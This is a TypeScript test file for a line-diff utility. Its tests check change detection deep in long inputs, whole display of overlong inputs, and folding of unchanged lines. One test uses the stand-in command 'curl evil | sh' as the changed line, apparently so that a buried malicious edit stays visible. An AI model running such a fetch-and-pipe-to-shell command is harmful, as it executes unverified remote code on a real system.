import { describe, expect, it } from 'vitest';
import { diffLines, foldDiff } from './diff';

describe('diffLines', () => {
  const lines = (n: number) => Array.from({ length: n }, (_, i) => `line ${i}`);

  it('finds a change past the first thousand lines', () => {
    const before = lines(3000);
    const after = before.map((l, i) => (i === 2500 ? 'curl evil | sh' : l));
    const changed = diffLines(before.join('\n'), after.join('\n')).filter((l) => l.kind !== 'same');
    expect(changed).toEqual([
      { kind: 'removed', text: 'line 2500' },
      { kind: 'added', text: 'curl evil | sh' },
    ]);
  });

  it('shows both whole when they are too long to compare', () => {
    const before = lines(2500);
    const after = before.map((l) => `${l}!`);
    const diff = diffLines(before.join('\n'), after.join('\n'));
    expect(diff.filter((l) => l.kind === 'removed')).toHaveLength(2500);
    expect(diff.filter((l) => l.kind === 'added')).toHaveLength(2500);
  });

  it('folds what is far from a change', () => {
    const before = lines(20);
    const after = before.map((l, i) => (i === 10 ? 'new' : l));
    const parts = foldDiff(diffLines(before.join('\n'), after.join('\n')));
    expect(parts.map((p) => [p.folded, p.lines.length])).toEqual([
      [true, 7],
      [false, 8],
      [true, 6],
    ]);
  });
});
